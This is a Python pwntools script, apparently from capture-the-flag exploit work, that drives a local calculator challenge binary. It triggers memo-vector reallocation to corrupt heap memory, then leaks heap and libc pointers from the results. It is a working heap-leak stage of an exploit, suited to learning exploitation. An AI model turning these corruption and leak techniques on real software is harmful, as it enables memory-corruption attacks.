#!/usr/bin/env python3
"""
Test heap layout to understand what can be corrupted at offset 16
"""
from pwn import *
import re

context.log_level = 'info'

def conn():
    if args.GDB:
        return gdb.debug('./calc/chall', '''
            set pagination off
            break *0x402d9d
            commands
                silent
                printf "getMemo(left) done, checking heap\\n"
                heap bins
                continue
            end
            continue
        ''')
    else:
        return process('./calc/chall')

def send_expr(p, expr, timeout=3):
    try:
        p.recvuntil(b'Enter expression (or quit): ', timeout=timeout)
        p.sendline(expr.encode() if isinstance(expr, str) else expr)
        line = p.recvline(timeout=timeout)
        if b'Result = ' in line:
            result = line.split(b'Result = ')[1].strip()
            try:
                return int(result.decode())
            except:
                return result.decode()
        return line.decode()
    except:
        return None

def reset(p):
    try:
        p.recvuntil(b'Enter expression (or quit): ', timeout=2)
        p.sendline(b'reset')
    except:
        pass

def to_unsigned(val, bits=128):
    if val < 0:
        return val + (1 << bits)
    return val

def main():
    p = conn()

    log.info("=== Testing different capacity boundaries ===")

    # Test each boundary and see what we can leak/write

    # For cap N->2N boundary:
    # - Need size = N-1 before trigger expression
    # - Expression adds: full_expr (if new), left (if new), right (if new)
    # - If size goes from N-1 to N+1, that's cap N->2N transition

    boundaries = [
        # (cap_before, entries_before, desc)
        (1, 0, "cap 1->2 (0x20->0x30)"),  # start empty
        (2, 1, "cap 2->4 (0x30->0x50)"),  # 1 entry
        (4, 3, "cap 4->8 (0x50->0x90)"),  # 3 entries
    ]

    heap_base = None

    for cap, entries, desc in boundaries:
        log.info(f"\n[{desc}]")
        reset(p)

        # Add entries to reach target size
        for i in range(entries):
            r = send_expr(p, str(10000 + i))
            log.info(f"  Added {10000+i}: {r}")

        # Now at size=entries, cap=cap
        # Add trigger expression
        target = 77777
        send_expr(p, str(target))  # This adds target to memo

        # Current size = entries + 1

        # Now trigger with compound expression
        # "A+B+target" adds: "A+B+target", "A+B", possibly A, B
        # We want getMemo(left="A+B") to trigger realloc

        # To trigger at cap N: need size >= N before getMemo(left)
        # getMemo(right) adds "target" (already exists -> no add)
        # So after getMemo(right), size = entries + 1
        # getMemo(left) adds "1+2" (new) -> size = entries + 2

        trigger = f"1+2+{target}"
        expected = 1 + 2 + target

        log.info(f"  Size before trigger: {entries + 1}")
        log.info(f"  Trigger: {trigger}")

        r = send_expr(p, trigger)
        log.info(f"  Result: {r} (expected: {expected})")

        if r is not None and not isinstance(r, str) and r != expected:
            leaked = to_unsigned(r - 3, 128)  # subtract 1+2=3
            low = leaked & ((1 << 64) - 1)
            high = (leaked >> 64) & ((1 << 64) - 1)
            log.success(f"  CORRUPTION! Low={hex(low)}, High={hex(high)}")

            if heap_base is None:
                heap_base = (low >> 12) << 12
                log.info(f"  Heap base: {hex(heap_base)}")

            # Analyze what we're reading
            # Offset 0 = tcache fd (safe-linked)
            # Offset 16 = ???

            # Check for patterns
            if low & 0xfff == 0:
                log.info(f"  Low is page-aligned: possible heap base")
            if 0x7f0000000000 <= low <= 0x7fffffffffff:
                log.success(f"  LIBC pointer in low!")
            if 0x7f0000000000 <= high <= 0x7fffffffffff:
                log.success(f"  LIBC pointer in high!")
        else:
            log.warning(f"  No corruption")

    # Now try to leak from different positions
    log.info("\n=== Testing read at different vector indices ===")
    reset(p)

    # Setup: add several entries
    entries = ["11111", "22222", "33333", "44444", "55555"]
    for e in entries:
        send_expr(p, e)

    log.info(f"Added {len(entries)} entries")

    # Try to read each entry back
    for i, e in enumerate(entries):
        r = send_expr(p, e)
        log.info(f"  Entry {i} ({e}): {r}")

    # Test expression that reads multiple entries
    r = send_expr(p, "11111+22222")
    log.info(f"  11111+22222 = {r} (expected: 33333)")

    r = send_expr(p, "33333+44444")
    log.info(f"  33333+44444 = {r} (expected: 77777)")

    p.interactive()

if __name__ == '__main__':
    main()
